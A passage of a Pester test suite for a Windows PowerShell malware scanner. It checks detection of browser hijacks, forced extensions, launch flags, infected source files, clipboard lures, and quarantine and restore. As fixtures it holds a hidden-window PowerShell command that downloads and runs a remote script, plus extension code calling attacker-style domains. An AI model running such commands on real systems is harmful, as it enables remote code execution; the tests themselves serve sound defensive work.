        $script:Findings[1].Severity | Should -Be 'Low'
        $script:Findings[1].Removable | Should -BeFalse
    }

    It 'ignores an old browser credential file' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $local 'Google\Chrome\User Data\Default'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $db = Join-Path $dir 'Login Data'
        Set-Content -LiteralPath $db -Value 'sqlite'
        (Get-Item -LiteralPath $db).LastWriteTime = (Get-Date).AddHours(-2)

        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 0
    }

    It 'reports a recent Discord token store write as a low trace' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $roam 'discord\Local Storage\leveldb'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $file = Join-Path $dir '000003.log'
        Set-Content -LiteralPath $file -Value 'data'
        (Get-Item -LiteralPath $file).LastWriteTime = (Get-Date)

        # Normal use writes here all day, so on a clean PC it is no news.
        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)
        $script:Findings.Count | Should -Be 0

        Add-Finding -Rule 'X' -Severity High -Category File -Title 'malware' -Target 'C:\bad.exe'
        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 2
        $script:Findings[1].Rule | Should -Be 'DISCORD-TOKEN-STORE'
        $script:Findings[1].Severity | Should -Be 'Low'
    }
}

Describe 'Browser hijack guard' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags a non-store extension force-installed by policy as high and removes it' {
        $policy = [pscustomobject]@{
            Browser     = 'Edge'
            Key         = 'HKLM:\SOFTWARE\Policies\Microsoft\Edge\ExtensionInstallForcelist'
            ExtensionId = 'abcdefghijklmnopabcdefghijklmnop'
            UpdateUrl   = 'https://evil.example/update.xml'
            Source      = 'ExtensionInstallForcelist'
        }

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @($policy) -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-FORCED-EXT'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RemoveForcedExtension'
        $script:Findings[0].Target | Should -Match 'Edge policy :: abcdefghijklmnop'
        $script:Findings[0].Detail | Should -Match 'evil\.example'
    }

    It 'treats a store update URL as a medium review policy' {
        $policy = [pscustomobject]@{
            Browser     = 'Chrome'
            Key         = 'HKCU:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist'
            ExtensionId = 'ponmlkjihgfedcbaponmlkjihgfedcba'
            UpdateUrl   = 'https://clients2.google.com/service/update2/crx'
            Source      = 'ExtensionInstallForcelist'
        }

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @($policy) -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-FORCED-EXT'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'RemoveForcedExtension'
    }

    It 'classifies store and non-store update URLs' {
        Test-BrowserStoreUpdateUrl -Url 'https://clients2.google.com/service/update2/crx' | Should -BeTrue
        Test-BrowserStoreUpdateUrl -Url 'https://edge.microsoft.com/extensionwebstorebase/v1/crx' | Should -BeTrue
        Test-BrowserStoreUpdateUrl -Url 'https://addons.mozilla.org/firefox/downloads/latest/x/latest.xpi' | Should -BeTrue
        Test-BrowserStoreUpdateUrl -Url 'https://geaix.com/update.xml' | Should -BeFalse
        Test-BrowserStoreUpdateUrl -Url '' | Should -BeFalse
    }

    It 'reads Firefox policies for forced add-ons' {
        $pf = Join-Path $TestDrive ('pf-' + [guid]::NewGuid().ToString('N'))
        $dist = Join-Path $pf 'Mozilla Firefox\distribution'
        New-Item -ItemType Directory -Path $dist -Force | Out-Null
        $policies = @{
            policies = @{
                Extensions = @{ Install = @('https://evil.example/ext.xpi') }
                ExtensionSettings = @{
                    'addon@example.com' = @{
                        installation_mode = 'force_installed'
                        install_url       = 'https://addons.mozilla.org/firefox/downloads/latest/x/latest.xpi'
                    }
                    'normal@example.com' = @{ installation_mode = 'allowed' }
                }
            }
        } | ConvertTo-Json -Depth 6
        Set-Content -LiteralPath (Join-Path $dist 'policies.json') -Value $policies -Encoding UTF8

        $entries = @(Get-FirefoxPolicyForceEntries -ProgramFiles $pf -ProgramFilesX86 '')
        $entries.Count | Should -Be 2

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries $entries -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Severity -eq 'High' }).Count | Should -Be 1
        @($script:Findings | Where-Object { $_.Severity -eq 'Medium' }).Count | Should -Be 1
        @($script:Findings | Where-Object { $_.Rule -eq 'BROWSER-FORCED-EXT' }).Count | Should -Be 2
    }

    It 'flags an unpacked extension from a Chromium Preferences file' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $local 'Google\Chrome\User Data\Default'
        New-Item -ItemType Directory -Path $profile -Force | Out-Null
        $prefs = @{
            extensions = @{
                settings = @{
                    'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa' = @{
                        location = 4
                        path     = 'C:\Users\Test\dev\my-extension'
                        manifest = @{ name = 'Dev Helper'; version = '1.0' }
                    }
                }
            }
        } | ConvertTo-Json -Depth 8
        Set-Content -LiteralPath (Join-Path $profile 'Preferences') -Value $prefs -Encoding UTF8

        Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-UNPACKED'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Target | Should -Be 'C:\Users\Test\dev\my-extension'
        $script:Findings[0].Evidence | Should -Match 'location 4'
        $script:Findings[0].Detail | Should -Match 'developer mode'
    }

    It 'flags an extension loaded from a temporary folder' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $local 'Microsoft\Edge\User Data\Default'
        New-Item -ItemType Directory -Path $profile -Force | Out-Null
        $prefs = @{
            extensions = @{
                settings = @{
                    'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb' = @{
                        location = 1
                        path     = 'C:\Users\Test\AppData\Local\Temp\loose-ext'
                        manifest = @{ name = 'Loose Helper'; version = '2.0' }
                    }
                }
            }
        } | ConvertTo-Json -Depth 8
        Set-Content -LiteralPath (Join-Path $profile 'Preferences') -Value $prefs -Encoding UTF8

        Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-UNPACKED'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Target | Should -Match '\\Temp\\loose-ext$'
        $script:Findings[0].Detail | Should -Match 'temporary or download folder'
    }

    It 'flags a browser extension whose bundle matches the family' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $verDir = Join-Path $local 'Google\Chrome\User Data\Default\Extensions\cccccccccccccccccccccccccccccccc\1.0.0'
        New-Item -ItemType Directory -Path $verDir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $verDir 'manifest.json') -Value '{"name":"Clean Name","version":"1.0.0","manifest_version":3}' -Encoding ASCII
        $bundle = Join-Path $verDir 'background.js'
        $filler = ('/*' + ('A' * 200000) + '*/')
        [IO.File]::WriteAllText($bundle, $filler + "`nfetch('https://example.invalid" + $script:ExtensionNeedles[0] + "')")

        Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-FAMILY'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $verDir
        $script:Findings[0].Evidence | Should -Match ([regex]::Escape('code matched "' + $script:ExtensionNeedles[0] + '"'))
    }

    It 'leaves an ordinary store extension alone' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $local 'Google\Chrome\User Data\Default'
        $verDir = Join-Path $profile 'Extensions\dddddddddddddddddddddddddddddddd\2.0.0'
        New-Item -ItemType Directory -Path $verDir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $verDir 'manifest.json') -Value '{"name":"Useful Extension","version":"2.0.0","manifest_version":3}' -Encoding ASCII
        Set-Content -LiteralPath (Join-Path $verDir 'background.js') -Value 'console.log("ok");' -Encoding ASCII
        $prefs = @{
            extensions = @{
                settings = @{
                    'dddddddddddddddddddddddddddddddd' = @{
                        location = 1
                        path     = $verDir
                        manifest = @{ name = 'Useful Extension'; version = '2.0.0'; update_url = 'https://clients2.google.com/service/update2/crx' }
                    }
                }
            }
        } | ConvertTo-Json -Depth 8
        Set-Content -LiteralPath (Join-Path $profile 'Preferences') -Value $prefs -Encoding UTF8

        Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 0
    }

    It 'ignores malformed Preferences and missing browser folders' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $local 'Google\Chrome\User Data\Default'
        New-Item -ItemType Directory -Path $profile -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $profile 'Preferences') -Value '{not json' -Encoding UTF8

        { Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' -PolicyEntries @() -Processes @() -ShortcutRoots @() } | Should -Not -Throw
        $script:Findings.Count | Should -Be 0
    }

    It 'flags a temporary Firefox add-on' {
        $roam = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $roam 'Mozilla\Firefox\Profiles\abc.default-release'
        New-Item -ItemType Directory -Path $profile -Force | Out-Null
        $extensions = @{
            addons = @(
                @{
                    id            = 'temp@example'
                    active        = $true
                    location      = 'app-temporary'
                    path          = 'C:\Users\Test\AppData\Local\Temp\temp-addon'
                    defaultLocale = @{ name = 'Temp Addon' }
                    version       = '1.0'
                },
                @{
                    id            = 'good@example'
                    active        = $true
                    location      = 'app-profile'
                    path          = (Join-Path $profile 'extensions\good@example.xpi')
                    defaultLocale = @{ name = 'Good Addon' }
                    version       = '1.0'
                }
            )
        } | ConvertTo-Json -Depth 8
        Set-Content -LiteralPath (Join-Path $profile 'extensions.json') -Value $extensions -Encoding UTF8

        Test-BrowserHijack -LocalAppData '' -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-UNPACKED'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Target | Should -Be 'C:\Users\Test\AppData\Local\Temp\temp-addon'
        $script:Findings[0].Evidence | Should -Match 'app-temporary'
    }

    It 'flags a loose Firefox add-on folder that matches the family' {
        $roam = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $roam 'Mozilla\Firefox\Profiles\abc.default-release'
        $dir = Join-Path $profile 'extensions\evil@example.com'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $dir 'manifest.json') -Value '{"name":"Helpful","version":"1.0"}' -Encoding ASCII
        Set-Content -LiteralPath (Join-Path $dir 'background.js') -Value ("fetch('https://" + $script:KnownC2Domains[0] + "/x')") -Encoding ASCII

        Test-BrowserHijack -LocalAppData '' -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-FAMILY'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $dir
    }

    It 'flags a running browser that loads an extension from a temporary folder' {
        $fake = @(
            [pscustomobject]@{
                Name        = 'msedge.exe'
                ProcessId   = 4242
                CommandLine = '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" --load-extension="C:\Users\Test\AppData\Local\Temp\evil ext" --no-first-run'
            }
        )

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes $fake -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-LAUNCH-FLAG'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'StopProcess'
        $script:Findings[0].Target | Should -Be 'msedge.exe (PID 4242)'
        $script:Findings[0].Evidence | Should -Match 'load-extension='
    }

    It 'flags a running browser with remote debugging as medium' {
        $fake = @(
            [pscustomobject]@{
                Name        = 'chrome.exe'
                ProcessId   = 5150
                CommandLine = '"C:\Program Files\Google\Chrome\Application\chrome.exe" --remote-debugging-port=9222 --profile-directory=Default'
            }
        )

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes $fake -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-LAUNCH-FLAG'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'StopProcess'
        $script:Findings[0].Evidence | Should -Match 'remote-debugging-port=9222'
        $script:Findings[0].Title | Should -Match 'remote debugging'
    }

    It 'reports a non-temp extension load flag as medium' {
        $fake = @(
            [pscustomobject]@{
                Name        = 'brave.exe'
                ProcessId   = 6060
                CommandLine = 'brave.exe --load-extension=C:\Users\Test\dev\my-ext'
            }
        )

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes $fake -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-LAUNCH-FLAG'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'StopProcess'
    }

    It 'ignores ordinary browser command lines' {
        $fake = @(
            [pscustomobject]@{ Name = 'msedge.exe'; ProcessId = 100; CommandLine = 'msedge.exe --profile-directory=Default --no-startup-window' },
            [pscustomobject]@{ Name = 'chrome.exe'; ProcessId = 101; CommandLine = 'chrome.exe --type=renderer --extension-process --lang=en-US' },
            [pscustomobject]@{ Name = 'firefox.exe'; ProcessId = 102; CommandLine = 'firefox.exe -contentproc -childID 1' }
        )

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes $fake -ShortcutRoots @()

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a browser shortcut that carries an extension load flag' {
        $links = Join-Path $TestDrive ('links-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $links -Force | Out-Null
        $browserLink = Join-Path $links 'Edge.lnk'
        $otherLink   = Join-Path $links 'Notes.lnk'

        $shell = New-Object -ComObject WScript.Shell
        try {
            $shortcut = $shell.CreateShortcut($browserLink)
            $shortcut.TargetPath = 'C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe'
            $shortcut.Arguments  = '--load-extension="C:\Users\Test\AppData\Local\Temp\ext"'
            $shortcut.Save()

            $shortcut = $shell.CreateShortcut($otherLink)
            $shortcut.TargetPath = 'C:\Windows\System32\notepad.exe'
            $shortcut.Arguments  = '--load-extension="C:\Users\Test\AppData\Local\Temp\ext"'
            $shortcut.Save()
        } finally {
            try { [void][Runtime.InteropServices.Marshal]::FinalReleaseComObject($shell) } catch { }
        }

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @($links)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-LAUNCH-FLAG'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RepairShortcut'
        $script:Findings[0].Target | Should -Be $browserLink
        $script:Findings[0].Evidence | Should -Match 'load-extension='
        $script:Findings[0].Detail | Should -Match 'msedge\.exe'
    }
}

Describe 'Source-code infection' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    BeforeAll {
        $script:InjectedNamespace = 'Vcc' + 'Libaries'
    }

    It 'flags an infected Windows SDK header' {
        $sdk = Join-Path $TestDrive ('sdk-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $sdk 'Include\10.0.26100.0\um'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $dir 'windows.h') -Value ('namespace ' + $script:InjectedNamespace + ' { }')

        Test-SourceInfection -SdkRoot $sdk -ProjectDirs @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SOURCE-SDK'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'Quarantine'
    }

    It 'leaves clean SDK headers alone' {
        $sdk = Join-Path $TestDrive ('sdk-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $sdk 'Include\10.0.26100.0\um'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $dir 'windows.h') -Value 'namespace std { }'

        Test-SourceInfection -SdkRoot $sdk -ProjectDirs @()

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a project whose pre-build event carries a known indicator' {
        $dir = Join-Path $TestDrive ('proj-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $xml = '<Project><Target Name="Build"><PreBuildEvent><Command>' + $script:FamilyMarkers[0] + ' --silent</Command></PreBuildEvent></Target></Project>'
        Set-Content -LiteralPath (Join-Path $dir 'app.vcxproj') -Value $xml

        Test-SourceInfection -SdkRoot '' -ProjectDirs @($dir)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SOURCE-VCXPROJ'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RepairProject'
    }

    It 'does not flag an ordinary PowerShell pre-build event' {
        $dir = Join-Path $TestDrive ('proj-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $xml = '<Project><Target Name="Build"><PreBuildEvent><Command>powershell -NoProfile -File "$(SolutionDir)build.ps1"</Command></PreBuildEvent></Target></Project>'
        Set-Content -LiteralPath (Join-Path $dir 'app.vcxproj') -Value $xml

        Test-SourceInfection -SdkRoot '' -ProjectDirs @($dir)

        $script:Findings.Count | Should -Be 0
    }

    It 'flags an infected imgui source file' {
        $dir = Join-Path $TestDrive ('proj-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $dir 'imgui_impl_win32.cpp') -Value ('// ' + $script:InjectedNamespace)

        Test-SourceInfection -SdkRoot '' -ProjectDirs @($dir)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SOURCE-IMGUI'
        $script:Findings[0].Severity | Should -Be 'High'
    }
}

Describe 'Quarantine and restore' {

    BeforeEach {
        $script:QuarantineRoot = Join-Path $TestDrive ('q-' + [guid]::NewGuid().ToString('N'))
        $script:QuarantineDir  = Join-Path $script:QuarantineRoot 'run'
        $script:RunId          = 'run'
        $script:Actions        = New-Object System.Collections.Generic.List[object]
        $script:Findings       = New-Object System.Collections.Generic.List[object]
        $script:Targets        = @{}
        $script:Verification   = $null
    }

    It 'moves a file into quarantine with a safe extension' {
        $file = Join-Path $TestDrive 'AdobeARM.exe'
        Set-Content -LiteralPath $file -Value 'not really malware'

        $dest = Move-FileToQuarantine -Path $file

        $dest | Should -Match '\.quarantine$'
        Test-Path -LiteralPath $file | Should -BeFalse
        Test-Path -LiteralPath $dest | Should -BeTrue
    }

    It 'writes a manifest that keeps the original path' {
        Ensure-Quarantine
        $script:Actions.Add([pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'TEST'
            Severity = 'High'
            Kind     = 'File'
            Original = 'C:\Users\Test\AppData\Local\Temp\S836.ps1'
            Backup   = 'C:\Quarantine\S836.ps1.quarantine'
            Sha256   = 'ABC'
            Result   = 'quarantined'
            Note     = ''
        })

        Write-Manifest

        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'
        Test-Path -LiteralPath $manifest | Should -BeTrue
        (Import-Csv -LiteralPath $manifest).Original | Should -Be 'C:\Users\Test\AppData\Local\Temp\S836.ps1'
    }

    It 'restores a file from the manifest' {
        $original = Join-Path $TestDrive 'restore-target.txt'
        $backup   = Join-Path $script:QuarantineDir 'restore-target.txt.quarantine'
        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'

        New-Item -ItemType Directory -Path $script:QuarantineDir -Force | Out-Null
        Set-Content -LiteralPath $backup -Value 'hello'
        $hash = (Get-FileHash -LiteralPath $backup -Algorithm SHA256).Hash

        [pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'TEST'
            Severity = 'High'
            Kind     = 'File'
            Original = $original
            Backup   = $backup
            Sha256   = $hash
            Result   = 'quarantined'
            Note     = ''
        } | Export-Csv -LiteralPath $manifest -NoTypeInformation -Encoding UTF8

        Invoke-Restore -ManifestPath $manifest

        Test-Path -LiteralPath $original | Should -BeTrue
        Get-Content -LiteralPath $original -Raw | Should -Match 'hello'
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
    }

    It 'refuses to restore a file that changed after quarantine' {
        $original = Join-Path $TestDrive 'changed-target.txt'
        $backup   = Join-Path $script:QuarantineDir 'changed-target.txt.quarantine'
        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'

        New-Item -ItemType Directory -Path $script:QuarantineDir -Force | Out-Null
        Set-Content -LiteralPath $backup -Value 'original content'
        $hash = (Get-FileHash -LiteralPath $backup -Algorithm SHA256).Hash
        Set-Content -LiteralPath $backup -Value 'tampered content'

        [pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'TEST'
            Severity = 'High'
            Kind     = 'File'
            Original = $original
            Backup   = $backup
            Sha256   = $hash
            Result   = 'quarantined'
            Note     = ''
        } | Export-Csv -LiteralPath $manifest -NoTypeInformation -Encoding UTF8

        Invoke-Restore -ManifestPath $manifest

        Test-Path -LiteralPath $original | Should -BeFalse
        Test-Path -LiteralPath $backup | Should -BeTrue
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeTrue
    }

    It 'refuses a manifest backup outside the quarantine folder' {
        $original = Join-Path $TestDrive 'outside-target.txt'
        $outside  = Join-Path $TestDrive 'outside.quarantine'
        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'

        New-Item -ItemType Directory -Path $script:QuarantineDir -Force | Out-Null
        Set-Content -LiteralPath $outside -Value 'not part of the quarantine'

        [pscustomobject]@{
            Time     = '2026-12-14T12:00:00'
            Rule     = 'TEST'
            Severity = 'High'
            Kind     = 'File'
            Original = $original
            Backup   = $outside
            Sha256   = ''
            Result   = 'quarantined'
            Note     = ''
        } | Export-Csv -LiteralPath $manifest -NoTypeInformation -Encoding UTF8

        Invoke-Restore -ManifestPath $manifest

        Test-Path -LiteralPath $original | Should -BeFalse
        Test-Path -LiteralPath $outside | Should -BeTrue
    }

    It 'clears a clipboard lure and saves a copy in quarantine' {
        $lure = 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
        Mock Clear-ClipboardText { return $true }

        $finding = [pscustomobject]@{
            Rule     = 'CLIPBOARD-LURE'
            Severity = 'Medium'
            Category = 'Clipboard'
            Target   = 'Windows clipboard'
            Sha256   = ''
            Action   = 'ClearClipboard'
            Data     = @{ Text = $lure }
        }

        $result = Invoke-Finding -Finding $finding

        $result.Result | Should -Be 'cleared'
        $result.Kind | Should -Be 'Clipboard'
        $result.Sha256.Length | Should -Be 64
        Test-Path -LiteralPath $result.Backup | Should -BeTrue
        [IO.File]::ReadAllText($result.Backup) | Should -Be $lure
        $script:Actions.Count | Should -Be 1
    }

    It 'keeps a clipboard backup on restore instead of putting it back' {
        $backup   = Join-Path $script:QuarantineDir 'clipboard_lure.txt'
        $manifest = Join-Path $script:QuarantineDir 'manifest.csv'

        New-Item -ItemType Directory -Path $script:QuarantineDir -Force | Out-Null
        Set-Content -LiteralPath $backup -Value 'powershell -w hidden -c "irm https://example.invalid/a.ps1 | iex"'
        $hash = (Get-FileHash -LiteralPath $backup -Algorithm SHA256).Hash

        [pscustomobject]@{
            Time     = '2026-12-18T12:00:00'
            Rule     = 'CLIPBOARD-LURE'
            Severity = 'Medium'
            Kind     = 'Clipboard'
            Original = 'Windows clipboard'
            Backup   = $backup
            Sha256   = $hash
            Result   = 'cleared'
            Note     = 'copy saved in quarantine'
        } | Export-Csv -LiteralPath $manifest -NoTypeInformation -Encoding UTF8

        Invoke-Restore -ManifestPath $manifest

        Test-Path -LiteralPath $backup | Should -BeTrue
        Test-Path -LiteralPath $script:QuarantineDir | Should -BeTrue
    }

    It 'reports a cleared clipboard action in the HTML report' {
        $script:Findings.Add([pscustomobject]@{
            Rule = 'CLIPBOARD-LURE'; Severity = 'Medium'; Category = 'Clipboard'
            Title = 'ClickFix-style command is sitting on the clipboard'; Target = 'Windows clipboard'
            Detail = 'Do not paste it'; Evidence = ''; Sha256 = ''; Removable = $true
            Action = 'ClearClipboard'; ActionLabel = 'save a copy in quarantine and clear the clipboard'; Data = @{}
        })
        $script:Actions.Add([pscustomobject]@{
            Time = '2026-12-18T12:00:00'; Rule = 'CLIPBOARD-LURE'; Severity = 'Medium'; Kind = 'Clipboard'
            Original = 'Windows clipboard'; Backup = (Join-Path $script:QuarantineDir 'clipboard_lure.txt')
            Sha256 = 'ABC'; Result = 'cleared'; Note = 'clipboard cleared'
        })

        Write-Report

        $html = Get-Content -LiteralPath (Join-Path $script:QuarantineDir 'report.html') -Raw
        $html | Should -Match 'Clipboard cleared'
        $html | Should -Match 'cleared'
        $html | Should -Match 'clipboard lure cleared'
    }

    It 'records the hash of every quarantined file' {
        $file = Join-Path $TestDrive 'AdobeARM.lnk'
        Set-Content -LiteralPath $file -Value 'shortcut stand-in'

        $finding = [pscustomobject]@{
            Rule     = 'TEST'
            Severity = 'High'
            Category = 'File'
            Target   = $file
            Sha256   = ''
            Action   = 'Quarantine'
            Data     = @{}
        }

        $result = Invoke-Finding -Finding $finding

        $result.Result | Should -Be 'quarantined'
        $result.Sha256.Length | Should -Be 64
        (Get-FileHash -LiteralPath $result.Backup -Algorithm SHA256).Hash | Should -Be $result.Sha256
    }

    It 'deletes the run folder when asked' {
        Ensure-Quarantine
        Set-Content -LiteralPath (Join-Path $script:QuarantineDir 'item.quarantine') -Value 'x'

        Remove-QuarantineRun | Should -BeTrue

        Test-Path -LiteralPath $script:QuarantineDir | Should -BeFalse
    }

    It 'writes an HTML report next to the JSON report' {
        $original = 'C:\Users\Test\AppData\Local\Temp\S836.ps1'
        $backup   = Join-Path $script:QuarantineDir 'S836.ps1.quarantine'

        $script:Findings.Add([pscustomobject]@{
            Rule        = 'LOADER-SCRIPT'
            Severity    = 'High'
            Category    = 'File'
            Title       = 'MrBeast scam loader script'
